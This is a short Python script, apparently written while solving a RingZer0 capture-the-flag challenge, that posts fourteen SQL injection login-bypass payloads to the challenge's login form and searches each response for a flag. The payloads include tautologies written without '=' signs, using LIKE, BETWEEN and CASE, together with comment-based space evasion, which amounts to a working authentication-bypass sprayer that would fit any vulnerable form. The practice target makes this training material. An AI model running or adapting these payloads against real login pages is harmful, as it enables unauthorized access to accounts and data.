#!/usr/bin/env python3
import re
import sys

import requests


BASE = "http://challenges.ringzer0ctf.com:10003/"
NONCE = sys.argv[1] if len(sys.argv) > 1 else "codex-noeq"


def clean(html):
    return re.sub(r"\s+", " ", re.sub(r"(?is)<[^>]+>", " ", html)).strip()


def post(username, password="x"):
    r = requests.post(BASE, data={"username": username, "password": password}, timeout=10)
    txt = clean(r.text)
    flags = re.findall(r"FLAG-[A-Za-z0-9_{}@!#$%^&*()+,./:;<=>?\\[\\]`|~'\"-]+", r.text)
    return r.status_code, len(r.text), flags, txt


def main():
    print(f"NONCE={NONCE}", flush=True)
    candidates = [
        ("u_or_gt_block_comment", "' or 2>1 /*", "x"),
        ("u_or_gt_trailing_quote", "' or 2>1 or 'a", "x"),
        ("u_or_gt_no_space", "'or'2'>'1", "x"),
        ("u_or_gt_c_comment_spaces", "'/**/or/**/2>1/**/", "x"),
        ("u_or_gt_admin_block", "admin' or 2>1 /*", "x"),
        ("u_or_gt_admin_no_space", "admin'or'2'>'1", "x"),
        ("p_or_gt_block", "admin", "' or 2>1 /*"),
        ("p_or_gt_no_space", "admin", "'or'2'>'1"),
        ("u_or_like_block", "' or 'a' LIKE 'a' /*", "x"),
        ("p_or_like_block", "admin", "' or 'a' LIKE 'a' /*"),
        ("u_or_between_block", "' or 2 BETWEEN 1 AND 3 /*", "x"),
        ("p_or_between_block", "admin", "' or 2 BETWEEN 1 AND 3 /*"),
        ("u_case_true", "' or CASE WHEN 2>1 THEN 1 END /*", "x"),
        ("p_case_true", "admin", "' or CASE WHEN 2>1 THEN 1 END /*"),
    ]
    for label, username, password in candidates:
        status, length, flags, txt = post(username, password)
        print(f"{label}: status={status} len={length} flags={flags} text={txt!r}", flush=True)


if __name__ == "__main__":
    main()
